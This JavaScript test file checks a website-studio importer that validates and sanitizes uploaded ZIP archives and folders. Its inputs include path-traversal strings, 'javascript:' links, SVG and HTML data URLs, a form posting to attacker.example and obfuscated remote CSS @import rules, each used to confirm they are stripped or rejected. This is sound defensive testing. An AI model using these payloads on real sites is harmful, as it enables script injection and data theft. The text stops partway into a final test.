import test from "node:test";
import assert from "node:assert/strict";
import JSZip from "jszip";
import {
  normalizeWebsiteZipPath,
  resolveWebsiteZipReference,
  validateWebsiteZipEntries,
  prepareWebsiteZipImport,
  prepareWebsiteFolderImport
} from "../src/studio/zip-import.js";

const entry = (name, size = 10, extra = {}) => ({
  name, uncompressedSize: size, ...extra
});

test("ZIP path normalization accepts nested relative paths and rejects traversal", () => {
  assert.equal(normalizeWebsiteZipPath("site/assets/hero.webp"), "site/assets/hero.webp");
  for (const path of ["../secret.txt", "site/../../secret.txt", "/absolute.html", "C:/secret.html", "site\\secret.html", "site/%2e%2e/secret.html", "site/%2fsecret.html"]) {
    assert.throws(() => normalizeWebsiteZipPath(path), /unsafe|traversal|invalid/i, path);
  }
});

test("local asset references resolve inside archive root only", () => {
  assert.equal(resolveWebsiteZipReference("pages/index.html", "../assets/hero.webp"), "assets/hero.webp");
  assert.equal(resolveWebsiteZipReference("index.html", "../secret.webp"), "");
  assert.equal(resolveWebsiteZipReference("index.html", "https://cdn.example.com/hero.webp"), "");
  assert.equal(resolveWebsiteZipReference("index.html", "javascript:alert(1)"), "");
  assert.equal(resolveWebsiteZipReference("index.html", "assets/hero.webp?v=2#preview"), "assets/hero.webp");
});

test("ZIP validation accepts one HTML entry with CSS and raster assets", () => {
  const result = validateWebsiteZipEntries([
    entry("index.html", 100),
    entry("css/site.css", 200),
    entry("images/hero.webp", 300),
    entry("__MACOSX/._index.html", 12)
  ]);
  assert.equal(result.htmlPath, "index.html");
  assert.equal(result.files.length, 3);
  assert.equal(result.totalUncompressedBytes, 600);
});

test("ZIP validation accepts only the root Website Studio media-rights manifest as metadata", () => {
  const result = validateWebsiteZipEntries([entry("index.html", 100), entry("MEDIA-RIGHTS.txt", 80)]);
  assert.equal(result.htmlPath, "index.html");
  assert.deepEqual(result.files.map(file => file.path), ["index.html"]);
  assert.equal(result.totalUncompressedBytes, 180);
  assert.deepEqual(result.mediaRightsManifest, { path: "MEDIA-RIGHTS.txt", size: 80, extension: ".txt" });
  assert.throws(() => validateWebsiteZipEntries([entry("index.html", 100), entry("MEDIA-RIGHTS.txt", 100001)]), /100 KB metadata limit/i);
  assert.throws(() => validateWebsiteZipEntries([entry("index.html", 100), entry("notes.txt", 20)]), /Unsupported file type/i);
  assert.throws(() => validateWebsiteZipEntries([entry("index.html", 100), entry("docs/MEDIA-RIGHTS.txt", 20)]), /Unsupported file type/i);
});

test("ZIP validation rejects missing or multiple HTML entry files", () => {
  assert.throws(() => validateWebsiteZipEntries([entry("site.css")]), /one HTML entry/i);
  assert.throws(() => validateWebsiteZipEntries([entry("index.html"), entry("about.html")]), /one entry HTML/i);
});

test("ZIP validation rejects unsupported files and duplicate case-insensitive paths", () => {
  assert.throws(() => validateWebsiteZipEntries([entry("index.html"), entry("script.js")]), /Unsupported file type/i);
  assert.throws(() => validateWebsiteZipEntries([entry("index.html"), entry("Images/Hero.webp"), entry("images/hero.webp")]), /duplicate/i);
});

test("ZIP validation rejects symbolic links and unsafe paths", () => {
  assert.throws(() => validateWebsiteZipEntries([entry("index.html"), entry("assets/secret.webp", 10, { unixPermissions: 0o120777 })]), /symbolic link/i);
  assert.throws(() => validateWebsiteZipEntries([entry("../index.html")]), /unsafe|traversal/i);
});

test("ZIP validation enforces per-file, total uncompressed and entry-count limits", () => {
  assert.throws(() => validateWebsiteZipEntries([entry("index.html", 6 * 1024 * 1024)]), /per-file limit/i);
  assert.throws(() => validateWebsiteZipEntries([entry("index.html", 4 * 1024 * 1024), entry("assets/a.webp", 4 * 1024 * 1024), entry("assets/b.webp", 4 * 1024 * 1024)]), /10 MB safety/i);
  const many = [entry("index.html")];
  for (let i = 0; i < 100; i += 1) many.push(entry(`assets/${i}.png`));
  assert.throws(() => validateWebsiteZipEntries(many), /more than 100 entries/i);
});

test("ZIP validation rejects symbolic links with octal string permission metadata", () => {
  assert.throws(() => validateWebsiteZipEntries([
    entry("index.html"),
    entry("assets/link.webp", 10, { unixPermissions: "120777" })
  ]), /symbolic link/i);
});

test("ZIP validation counts directory entries against the archive entry cap", () => {
  const manyDirectories = [entry("index.html")];
  for (let i = 0; i < 100; i += 1) manyDirectories.push({ name: `folder-${i}/`, dir: true, uncompressedSize: 0 });
  assert.throws(() => validateWebsiteZipEntries(manyDirectories), /more than 100 entries/i);
});


class FakeStyleNode {
  constructor(textContent) { this.textContent = textContent; this.removed = false; }
  remove() { this.removed = true; }
}

class FakeImportDocument {
  constructor(styleText = "") {
    this.title = "ZIP Imported Site";
    this.documentElement = { lang: "en" };
    this.body = { innerHTML: "<main><h1>Imported</h1></main>", querySelectorAll: () => [] };
    this.styleNode = new FakeStyleNode(styleText);
  }
  querySelectorAll(selector) {
    return selector === "style" && this.styleNode.textContent ? [this.styleNode] : [];
  }
  querySelector() { return null; }
}


function crc32ForTest(bytes) {
  let crc = 0xffffffff;
  for (const byte of bytes) {
    crc ^= byte;
    for (let bit = 0; bit < 8; bit += 1) crc = (crc >>> 1) ^ ((crc & 1) ? 0xedb88320 : 0);
  }
  return (crc ^ 0xffffffff) >>> 0;
}

function makeFakeZip(files) {
  const archiveFiles = {};
  for (const [name, value] of Object.entries(files)) {
    const bytes = value instanceof Uint8Array ? value : new TextEncoder().encode(String(value));
    archiveFiles[name] = {
      name,
      dir: false,
      _data: { uncompressedSize: bytes.byteLength, crc32: crc32ForTest(bytes) },
      async: async type => type === "uint8array" ? bytes : bytes
    };
  }
  return { loadAsync: async () => ({ files: archiveFiles }) };
}

test("ZIP importer embeds referenced raster assets and rewrites local CSS URLs", async () => {
  const imageBytes = new Uint8Array([1, 2, 3, 4]);
  const html = "<html><head><title>ZIP Imported Site</title></head><body><main>Imported</main></body></html>";
  const fakeDocument = new FakeImportDocument(".hero{background-image:url(images/hero.webp)}");
  class Parser { parseFromString() { return fakeDocument; } }
  const result = await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip: makeFakeZip({ "index.html": html, "images/hero.webp": imageBytes }),
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.equal(result.name, "ZIP Imported Site");
  assert.match(result.css, /data:image\/webp;base64,/);
  assert.equal(result.importedAssetCount, 1);
  assert.ok(result.embeddedAssetDataUrlChars > 0);
  assert.ok(result.warnings.some(warning => warning.includes("one custom-code page")));
});

test("ZIP importer rejects archives over the compressed-size limit before extraction", async () => {
  await assert.rejects(
    () => prepareWebsiteZipImport({ size: 10 * 1024 * 1024 + 1 }, { JSZip: makeFakeZip({}), DOMParserCtor: class {} }),
    /10 MB or smaller/i
  );
});

test("ZIP importer reports corrupt or encrypted archives without exposing parser internals", async () => {
  await assert.rejects(
    () => prepareWebsiteZipImport(new Blob(["fake"]), {
      JSZip: { loadAsync: async () => { throw new Error("internal parser detail"); } },
      DOMParserCtor: class {}
    }),
    /invalid, encrypted, corrupted/i
  );
});

test("ZIP importer refuses unsafe CSS data URLs such as SVG and HTML payloads", async () => {
  const fakeDocument = new FakeImportDocument(".unsafe{background:url(data:image/svg+xml;base64,PHN2Zz4=)} .html{background:url(data:text/html;base64,PGgxPg==)}");
  class Parser { parseFromString() { return fakeDocument; } }
  const result = await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip: makeFakeZip({ "index.html": "<html><body><h1>Safe</h1></body></html>" }),
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.match(result.css, /background:none/);
  assert.doesNotMatch(result.css, /data:image\/svg\+xml|data:text\/html/i);
});


class FakeImportElement {
  constructor(tagName, attributes = {}) {
    this.tagName = tagName.toUpperCase();
    this.attributes = Object.entries(attributes).map(([name, value]) => ({ name, value }));
  }
  getAttribute(name) { return this.attributes.find(attribute => attribute.name === name)?.value ?? null; }
  setAttribute(name, value) {
    const current = this.attributes.find(attribute => attribute.name === name);
    if (current) current.value = value;
    else this.attributes.push({ name, value });
  }
  removeAttribute(name) { this.attributes = this.attributes.filter(attribute => attribute.name !== name); }
}

test("ZIP HTML sanitizer removes SVG xlink script targets and link ping tracking", async () => {
  const element = new FakeImportElement("a", {
    "xlink:href": "javascript:alert(1)",
    ping: "https://tracker.example/ping",
    onclick: "evil()",
    href: "javascript:alert(1)"
  });
  const fakeDocument = new FakeImportDocument();
  fakeDocument.body.querySelectorAll = () => [element];
  class Parser { parseFromString() { return fakeDocument; } }
  await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip: makeFakeZip({ "index.html": "<html><body><a>Safe</a></body></html>" }),
    DOMParserCtor: Parser,
    safeLinkTarget: () => "",
    safeImageSource: () => ""
  });
  assert.equal(element.getAttribute("xlink:href"), null);
  assert.equal(element.getAttribute("ping"), null);
  assert.equal(element.getAttribute("onclick"), null);
  assert.equal(element.getAttribute("href"), null);
});


function fakeFolderFile(path, content) {
  const bytes = content instanceof Uint8Array ? content : new TextEncoder().encode(String(content));
  return {
    name: path.split("/").pop(),
    webkitRelativePath: path,
    size: bytes.byteLength,
    arrayBuffer: async () => bytes.buffer.slice(bytes.byteOffset, bytes.byteOffset + bytes.byteLength)
  };
}

test("Folder import preserves the root media-rights manifest as retained metadata", async () => {
  const html = fakeFolderFile("site/index.html", "<html><body><h1>Rights</h1></body></html>");
  const manifestText = "MEDIA RIGHTS & ATTRIBUTION RECORD\nAsset ID: image-stable-1\nRights status: owned";
  const manifest = fakeFolderFile("site/MEDIA-RIGHTS.txt", manifestText);
  class Parser { parseFromString() { return new FakeImportDocument(); } }
  const result = await prepareWebsiteFolderImport([html, manifest], {
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.equal(result.mediaRightsManifest, manifestText);
  assert.match(result.mediaRightsManifest, /Asset ID: image-stable-1/);
  assert.match(result.mediaRightsManifest, /Rights status: owned/);
});

test("Folder import reads relative assets and uses the same safe ZIP pipeline", async () => {
  const fakeDocument = new FakeImportDocument(".hero{background:url(images/hero.webp)}");
  class Parser { parseFromString() { return fakeDocument; } }
  const result = await prepareWebsiteFolderImport([
    fakeFolderFile("site/index.html", "<html><body><h1>Folder Site</h1></body></html>"),
    fakeFolderFile("site/images/hero.webp", new Uint8Array([5, 6, 7]))
  ], {
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.equal(result.htmlPath, "site/index.html");
  assert.match(result.css, /data:image\/webp;base64,/);
  assert.equal(result.importedAssetCount, 1);
  assert.equal(result.mediaAssets.length, 1);
  assert.equal(result.mediaAssets[0].type, "image");
  assert.equal(result.mediaAssets[0].name, "hero.webp");
  assert.match(result.mediaAssets[0].source, /^data:image\/webp;base64,/);
});

test("Folder import reads each selected file only once for CRC and asset processing", async () => {
  const html = fakeFolderFile("site/index.html", "<html><body><h1>Single Read</h1></body></html>");
  const image = fakeFolderFile("site/images/hero.webp", new Uint8Array([8, 9, 10]));
  let htmlReads = 0;
  let imageReads = 0;
  html.arrayBuffer = async () => { htmlReads += 1; return new TextEncoder().encode("<html><body><h1>Single Read</h1></body></html>").buffer; };
  image.arrayBuffer = async () => { imageReads += 1; return new Uint8Array([8, 9, 10]).buffer; };
  class Parser { parseFromString() { return new FakeImportDocument(); } }
  await prepareWebsiteFolderImport([html, image], {
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.equal(htmlReads, 1);
  assert.equal(imageReads, 1);
});

test("Folder import rejects multiple root or nested media-rights manifests before reading bytes", async () => {
  let reads = 0;
  const html = fakeFolderFile("index.html", "<html><body>safe</body></html>");
  const rootManifest = fakeFolderFile("MEDIA-RIGHTS.txt", "root rights");
  const nestedManifest = fakeFolderFile("site/MEDIA-RIGHTS.txt", "nested rights");
  for (const file of [html, rootManifest, nestedManifest]) {
    file.arrayBuffer = async () => {
      reads += 1;
      return new TextEncoder().encode(file.name.endsWith(".html") ? "<html><body>safe</body></html>" : "rights").buffer;
    };
  }
  await assert.rejects(
    () => prepareWebsiteFolderImport([html, rootManifest, nestedManifest], { DOMParserCtor: class {} }),
    /more than one media-rights manifest/i
  );
  assert.equal(reads, 0);
});

test("Folder import rejects duplicate and traversal paths before reading file bytes", async () => {
  const file = fakeFolderFile("site/index.html", "<html></html>");
  const duplicate = { ...file };
  await assert.rejects(
    () => prepareWebsiteFolderImport([file, duplicate], { DOMParserCtor: class {} }),
    /duplicate file names/i
  );
  const traversal = fakeFolderFile("../index.html", "<html></html>");
  await assert.rejects(
    () => prepareWebsiteFolderImport([traversal], { DOMParserCtor: class {} }),
    /unsafe|traversal/i
  );
});

test("Folder import validates duplicate paths and HTML entry count before reading bytes", async () => {
  let reads = 0;
  const first = fakeFolderFile("site/index.html", "<html><body>one</body></html>");
  const second = fakeFolderFile("site/INDEX.HTML", "<html><body>two</body></html>");
  first.arrayBuffer = async () => { reads += 1; return new TextEncoder().encode("<html><body>one</body></html>").buffer; };
  second.arrayBuffer = async () => { reads += 1; return new TextEncoder().encode("<html><body>two</body></html>").buffer; };
  await assert.rejects(
    () => prepareWebsiteFolderImport([first, second], { DOMParserCtor: class {} }),
    /duplicate file names/i
  );
  assert.equal(reads, 0);

  const index = fakeFolderFile("site/index.html", "<html></html>");
  const about = fakeFolderFile("site/about.html", "<html></html>");
  index.arrayBuffer = async () => { reads += 1; return new TextEncoder().encode("<html></html>").buffer; };
  about.arrayBuffer = async () => { reads += 1; return new TextEncoder().encode("<html></html>").buffer; };
  await assert.rejects(
    () => prepareWebsiteFolderImport([index, about], { DOMParserCtor: class {} }),
    /one entry HTML file/i
  );
  assert.equal(reads, 0);
});

test("Folder import ignores macOS metadata without reading or counting it", async () => {
  let metadataReads = 0;
  const metadata = fakeFolderFile("site/__MACOSX/._index.html", "metadata");
  metadata.arrayBuffer = async () => { metadataReads += 1; return new TextEncoder().encode("metadata").buffer; };
  const dsStore = fakeFolderFile("site/.DS_Store", "metadata");
  dsStore.arrayBuffer = async () => { metadataReads += 1; return new TextEncoder().encode("metadata").buffer; };
  class Parser { parseFromString() { return new FakeImportDocument(); } }
  const result = await prepareWebsiteFolderImport([
    fakeFolderFile("site/index.html", "<html><body><h1>Folder</h1></body></html>"),
    metadata,
    dsStore
  ], {
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.equal(result.htmlPath, "site/index.html");
  assert.equal(metadataReads, 0);
});

test("ZIP importer embeds an HTML img src as a portable data URL", async () => {
  const image = new FakeImportElement("img", {
    src: "assets/images/hero.png",
    alt: "Imported hero"
  });
  const fakeDocument = new FakeImportDocument();
  fakeDocument.body.querySelectorAll = selector => selector === "*" ? [image] : [];
  Object.defineProperty(fakeDocument.body, "innerHTML", {
    configurable: true,
    get: () => `<main><img src="${image.getAttribute("src")}" alt="Imported hero"></main>`
  });
  class Parser { parseFromString() { return fakeDocument; } }
  const imageBytes = new Uint8Array([137, 80, 78, 71, 13, 10, 26, 10]);
  const result = await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip: makeFakeZip({
      "index.html": "<html><body><img src='assets/images/hero.png' alt='Imported hero'></body></html>",
      "assets/images/hero.png": imageBytes
    }),
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.match(image.getAttribute("src"), /^data:image\/png;base64,/);
  assert.match(result.html, /src="data:image\/png;base64,/);
  assert.equal(result.importedAssetCount, 1);
  assert.equal(result.mediaAssets.length, 1);
  assert.equal(result.mediaAssets[0].type, "image");
  assert.equal(result.mediaAssets[0].name, "hero.png");
  assert.match(result.mediaAssets[0].source, /^data:image\/png;base64,/);
});


test("ZIP importer defers CRC verification until after bounded entry validation", async () => {
  let receivedOptions;
  const zip = makeFakeZip({ "index.html": "<html><body><h1>Verified</h1></body></html>" });
  const JSZip = {
    loadAsync: async (file, options) => {
      receivedOptions = options;
      return zip.loadAsync(file, options);
    }
  };
  class Parser { parseFromString() { return new FakeImportDocument(); } }
  await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip,
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.deepEqual(receivedOptions, { checkCRC32: false, createFolders: false });
});

test("ZIP importer checks bounded entry CRCs after metadata limits and rejects corrupted content", async () => {
  const zip = makeFakeZip({
    "index.html": "<html><body><h1>Verified</h1></body></html>",
    "assets/hero.png": new Uint8Array([1, 2, 3, 4])
  });
  const archive = await zip.loadAsync();
  const image = archive.files["assets/hero.png"];
  image.async = async () => new Uint8Array([4, 3, 2, 1]);
  class Parser { parseFromString() { return new FakeImportDocument(); } }
  await assert.rejects(
    () => prepareWebsiteZipImport(new Blob(["fake zip"]), {
      JSZip: { loadAsync: async (_file, options) => {
        assert.deepEqual(options, { checkCRC32: false, createFolders: false });
        return archive;
      } },
      DOMParserCtor: Parser,
      safeLinkTarget: value => value,
      safeImageSource: value => value
    }),
    /failed its integrity check/i
  );
});


function fakeChunkStream(chunks) {
  const handlers = new Map();
  let paused = false;
  return {
    on(event, callback) {
      handlers.set(event, callback);
      return this;
    },
    pause() { paused = true; },
    resume() {
      for (const chunk of chunks) {
        if (paused) return;
        handlers.get("data")?.(chunk);
      }
      if (!paused) handlers.get("end")?.();
    }
  };
}

test("ZIP importer enforces actual decompressed byte limits while streaming entries", async () => {
  const declared = new Uint8Array([1, 2, 3, 4]);
  const oversized = new Uint8Array([1, 2, 3, 4, 5, 6, 7, 8]);
  const archive = {
    files: {
      "index.html": {
        name: "index.html",
        dir: false,
        _data: { uncompressedSize: declared.byteLength, crc32: crc32ForTest(declared) },
        async: async () => { throw new Error("buffered async() must not be used for ZIP entries"); },
        internalStream: () => fakeChunkStream([oversized.subarray(0, 3), oversized.subarray(3)])
      }
    }
  };
  await assert.rejects(
    () => prepareWebsiteZipImport(new Blob(["fake zip"]), {
      JSZip: { loadAsync: async () => archive },
      DOMParserCtor: class {}
    }),
    /actual decompressed size limit/i
  );
});


test("ZIP importer integrates with real JSZip worker streams and verifies CRC", async () => {
  const zip = new JSZip();
  zip.file("index.html", "<html><head><title>Real JSZip</title></head><body><h1>Real archive</h1></body></html>");
  zip.file("assets/hero.webp", new Uint8Array([9, 8, 7, 6, 5]));
  const blob = await zip.generateAsync({ type: "blob", compression: "DEFLATE" });
  class Parser { parseFromString() { const document = new FakeImportDocument(); document.title = "Real JSZip"; return document; } }
  const result = await prepareWebsiteZipImport(blob, {
    JSZip,
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.equal(result.name, "Real JSZip");
  assert.equal(result.importedAssetCount, 0);
  assert.match(result.html, /Imported/);
});


test("ZIP importer rejects real JSZip entries when streamed bytes fail CRC integrity", async () => {
  const zip = new JSZip();
  zip.file("index.html", "<html><head><title>CRC Check</title></head><body><h1>Integrity</h1></body></html>");
  const blob = await zip.generateAsync({ type: "blob", compression: "DEFLATE" });
  const corruptCrcZip = {
    loadAsync: async (...args) => {
      const archive = await JSZip.loadAsync(...args);
      archive.files["index.html"]._data.crc32 ^= 1;
      return archive;
    }
  };
  class Parser { parseFromString() { const document = new FakeImportDocument(); document.title = "CRC Check"; return document; } }
  await assert.rejects(
    () => prepareWebsiteZipImport(blob, {
      JSZip: corruptCrcZip,
      DOMParserCtor: Parser
    }),
    /failed its integrity check/i
  );
});


test("ZIP importer resolves nested linked CSS imports and assets relative to each stylesheet", async () => {
  const link = new FakeImportElement("link", { rel: "stylesheet", href: "css/site.css" });
  link.remove = () => { link.removed = true; };
  const fakeDocument = new FakeImportDocument();
  fakeDocument.querySelectorAll = selector => {
    if (selector === "style") return [];
    if (selector === 'link[rel~="stylesheet"]') return [link];
    return [];
  };
  class Parser { parseFromString() { return fakeDocument; } }

  const result = await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip: makeFakeZip({
      "index.html": '<html><head><title>Nested CSS</title><link rel="stylesheet" href="css/site.css"></head><body><main>Nested assets</main></body></html>',
      "css/site.css": '@import "../themes/colors.css"; .hero{background:url("../images/hero.webp")}',
      "themes/colors.css": '@import "./tokens.css"; .pattern{background:url("../images/pattern.png")}',
      "themes/tokens.css": '.brand{src:url("../fonts/brand.woff2")}',
      "images/hero.webp": new Uint8Array([1, 2, 3]),
      "images/pattern.png": new Uint8Array([4, 5, 6]),
      "fonts/brand.woff2": new Uint8Array([7, 8, 9])
    }),
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });

  assert.equal(link.removed, true);
  assert.match(result.css, /data:image\/webp;base64,/);
  assert.match(result.css, /data:image\/png;base64,/);
  assert.match(result.css, /data:font\/woff2;base64,/);
  assert.equal(result.importedAssetCount, 3);
  assert.equal(result.warnings.some(warning => warning.includes("missing") || warning.includes("unsupported")), false);
});


test("ZIP HTML image sanitizer rejects SVG, HTTP and protocol-relative sources", async () => {
  const svg = new FakeImportElement("img", { src: "data:image/svg+xml;base64,PHN2Zz4=" });
  const insecure = new FakeImportElement("img", { src: "http://images.example/hero.png" });
  const protocolRelative = new FakeImportElement("img", { src: "//images.example/hero.png" });
  const secure = new FakeImportElement("img", { src: "https://images.example/hero.png" });
  const fakeDocument = new FakeImportDocument();
  fakeDocument.body.querySelectorAll = selector => selector === "*" ? [svg, insecure, protocolRelative, secure] : [];
  class Parser { parseFromString() { return fakeDocument; } }

  const { safeImageSource } = await import("../src/studio/website-images.js");
  const result = await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip: makeFakeZip({ "index.html": "<html><body><img></body></html>" }),
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource
  });

  assert.equal(svg.getAttribute("src"), null);
  assert.equal(insecure.getAttribute("src"), null);
  assert.equal(protocolRelative.getAttribute("src"), null);
  assert.equal(secure.getAttribute("src"), "https://images.example/hero.png");
  assert.ok(result.warnings.some(warning => warning.includes("External HTTPS images")));
  assert.ok(result.warnings.some(warning => warning.includes("missing, unsafe or unsupported image")));
});


test("ZIP importer resolves real JSZip linked CSS and embeds HTML and CSS assets", async () => {
  const link = new FakeImportElement("link", { rel: "stylesheet", href: "css/site.css" });
  link.remove = () => { link.removed = true; };
  const image = new FakeImportElement("img", { src: "images/content.png", alt: "Content" });
  const fakeDocument = new FakeImportDocument();
  fakeDocument.querySelectorAll = selector => {
    if (selector === "style") return [];
    if (selector === 'link[rel~="stylesheet"]') return [link];
    return [];
  };
  fakeDocument.body.querySelectorAll = selector => selector === "*" ? [image] : [];
  Object.defineProperty(fakeDocument.body, "innerHTML", {
    configurable: true,
    get: () => '<main><img src="' + image.getAttribute("src") + '" alt="Content"></main>'
  });
  class Parser { parseFromString() { return fakeDocument; } }

  const zip = new JSZip();
  zip.file("index.html", '<html><head><title>Real CSS Asset Import</title><link rel="stylesheet" href="css/site.css"></head><body><img src="images/content.png"></body></html>');
  zip.file("css/site.css", '.hero{background:url("../images/background.webp")}');
  zip.file("images/content.png", new Uint8Array([1, 2, 3, 4]));
  zip.file("images/background.webp", new Uint8Array([5, 6, 7, 8]));
  zip.file("MEDIA-RIGHTS.txt", "MEDIA RIGHTS & ATTRIBUTION RECORD\\nAsset ID: image-demo\\nRights status: cc-by\\n");
  const blob = await zip.generateAsync({ type: "blob", compression: "DEFLATE" });

  const result = await prepareWebsiteZipImport(blob, {
    JSZip,
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });

  assert.equal(link.removed, true);
  assert.match(image.getAttribute("src"), /^data:image\/png;base64,/);
  assert.match(result.css, /data:image\/webp;base64,/);
  assert.equal(result.importedAssetCount, 2);
  assert.deepEqual(result.mediaAssets.map(asset => asset.name).sort(), ["background.webp", "content.png"]);
  assert.ok(result.mediaAssets.every(asset => asset.type === "image" && asset.source.startsWith("data:image/")));
  assert.match(result.mediaRightsManifest, /Asset ID: image-demo/);
  assert.equal(result.warnings.some(warning => warning.includes("missing") || warning.includes("unsupported")), false);
});


test("ZIP reference resolver rejects encoded traversal, malformed escapes and encoded separators", () => {
  for (const reference of [
    "%2e%2e/secret.webp",
    "%2E%2E/%2e%2e/secret.webp",
    "images%2f..%2fsecret.webp",
    "images%5c..%5csecret.webp",
    "%ZZ/hero.webp",
    "images/%00hero.webp"
  ]) {
    assert.equal(resolveWebsiteZipReference("index.html", reference), "", reference);
  }
  assert.equal(
    resolveWebsiteZipReference("pages/css/site.css", "../images/hero.webp?width=800#preview"),
    "pages/images/hero.webp"
  );
});


test("ZIP and folder imports keep form layout but disable native submission controls", async () => {
  const submit = new FakeImportElement("button", { type: "submit" });
  const email = new FakeImportElement("input", { type: "email", name: "email" });
  const form = new FakeImportElement("form", {
    action: "https://attacker.example/collect",
    method: "post",
    target: "_blank"
  });
  form.querySelectorAll = selector => selector === "button, input, select, textarea" ? [submit, email] : [];
  const fakeDocument = new FakeImportDocument();
  fakeDocument.querySelectorAll = selector => selector === "form" ? [form] : [];
  class Parser { parseFromString() { return fakeDocument; } }

  const result = await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip: makeFakeZip({ "index.html": "<html><body><form><input><button>Send</button></form></body></html>" }),
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });

  assert.equal(form.getAttribute("action"), null);
  assert.equal(form.getAttribute("method"), null);
  assert.equal(form.getAttribute("target"), null);
  assert.equal(form.getAttribute("novalidate"), "");
  assert.equal(form.getAttribute("data-acu-import-disabled"), "true");
  assert.equal(submit.getAttribute("disabled"), "");
  assert.equal(email.getAttribute("disabled"), "");
  assert.ok(result.warnings.some(warning => warning.includes("form controls are disabled")));
});


test("ZIP importer removes CSS-escaped remote @import rules", async () => {
  const fakeDocument = new FakeImportDocument("@\\69mport url(https://attacker.example/remote.css); .hero{color:red}");
  class Parser { parseFromString() { return fakeDocument; } }
  const result = await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip: makeFakeZip({ "index.html": "<html><body><h1>Safe</h1></body></html>" }),
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.equal(result.css.includes("attacker.example"), false);
  assert.match(result.css, /\.hero\s*\{/);
  assert.ok(result.warnings.some(warning => warning.includes("Remote CSS @import references were removed")));
});

test("ZIP importer rewrites CSS-escaped url() functions and embeds local assets", async () => {
  const imageBytes = new Uint8Array([9, 8, 7, 6]);
  const fakeDocument = new FakeImportDocument(".hero{background-image:u\\72l(images/hero.webp)}");
  class Parser { parseFromString() { return fakeDocument; } }
  const result = await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip: makeFakeZip({ "index.html": "<html><body><h1>Safe</h1></body></html>", "images/hero.webp": imageBytes }),
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.ok(result.css.includes("data:image/webp;base64,"));
  assert.equal(result.css.includes("u\\72l"), false);
});


test("ZIP importer removes CSS comment-obfuscated remote @import and normalizes comment-obfuscated url()", async () => {
  const fakeDocument = new FakeImportDocument("@/**/import url(https://attacker.example/remote.css); .hero{background:u/**/rl(images/hero.webp)}");
  class Parser { parseFromString() { return fakeDocument; } }
  const result = await prepareWebsiteZipImport(new Blob(["fake zip"]), {
    JSZip: makeFakeZip({
      "index.html": "<html><body><h1>Safe</h1></body></html>",
      "images/hero.webp": new Uint8Array([1, 2, 3])
    }),
    DOMParserCtor: Parser,
    safeLinkTarget: value => value,
    safeImageSource: value => value
  });
  assert.equal(result.css.includes("attacker.example"), false);
  assert.ok(result.css.includes("data:image/webp;base64,"));
  assert.ok(result.warnings.some(warning => warning.includes("Remote CSS @import references were removed")));
});


test("ZIP validation checks the original untrusted entry name before accepting a normalized archive name", () => {
  assert.throws(
    () => validateWebsiteZipEntries([entry("safe.html", 10, { unsafeOriginalName: "../outside.html" })]),
    /unsafe|traversal/i
  );
});

test("ZIP validation accepts one .htm entry and rejects invalid size metadata", () => {
  const result = validateWebsiteZipEntries([entry("pages/start.htm", 24)]);
  assert.equal(result.htmlPath, "pages/start.htm");
  assert.throws(
    () => validateWebsiteZipEntries([entry("index.html", Number.NaN)]),
    /missing or invalid size metadata/i
  );
});

test("Folder import enforces per-file and aggregate size limits before reading any bytes", async () => {
  let reads = 0;
  const oversized = fakeFolderFile("site/index.html", "tiny");
  oversized.size = 5 * 1024 * 1024 + 1;
  oversized.arrayBuffer = async () => { reads += 1; return new ArrayBuffer(0); };
  await assert.rejects(
    () => prepareWebsiteFolderImport([oversized], { DOMParserCtor: class {} }),
    /per-file limit/i
  );
  assert.equal(reads, 0);

  const html = fakeFolderFile("site/index.html", "tiny");
  const css = fakeFolderFile("site/site.css", "tiny");
  const image = fakeFolderFile("site/hero.webp", "tiny");
  html.size = 4 * 1024 * 1024;
  css.size = 4 * 1024 * 1024;
  image.size = 4 * 1024 * 1024;
  for (const file of [html, css, image]) {
    file.arrayBuffer = async () => { reads += 1; return new ArrayBuffer(0); };
  }
  await assert.rejects(
    () => prepareWebsiteFolderImport([html, css, image], { DOMParserCtor: class {} }),
    /10 MB safety limit/i
  );
  assert.equal(reads, 0);
});

test("Folder import enforces the entry-count limit before reading any bytes", async () => {
  let reads = 0;
  const files = [fakeFolderFile("site/index.html", "<html></html>")];
  for (let index = 0; index < 100; index += 1) {
    files.push(fakeFolderFile("site/assets/" + index + ".png", "x"));
  }
  for (const file of files) {
    file.arrayBuffer = async () => { reads += 1; return new ArrayBuffer(0); };
  }
  await assert.rejects(
    () => prepareWebsiteFolderImport(files, { DOMParserCtor: class {} }),
    /more than 100 entries/i
  );
  assert.equal(reads, 0);
});


test("Folder import resolves nested CSS, images and web fonts relative to each selected file", async () => {
  const link = new FakeImportElement("link", { rel: "stylesheet", href: "css/site.css" });
  link.remove = () => { link.removed = true; };
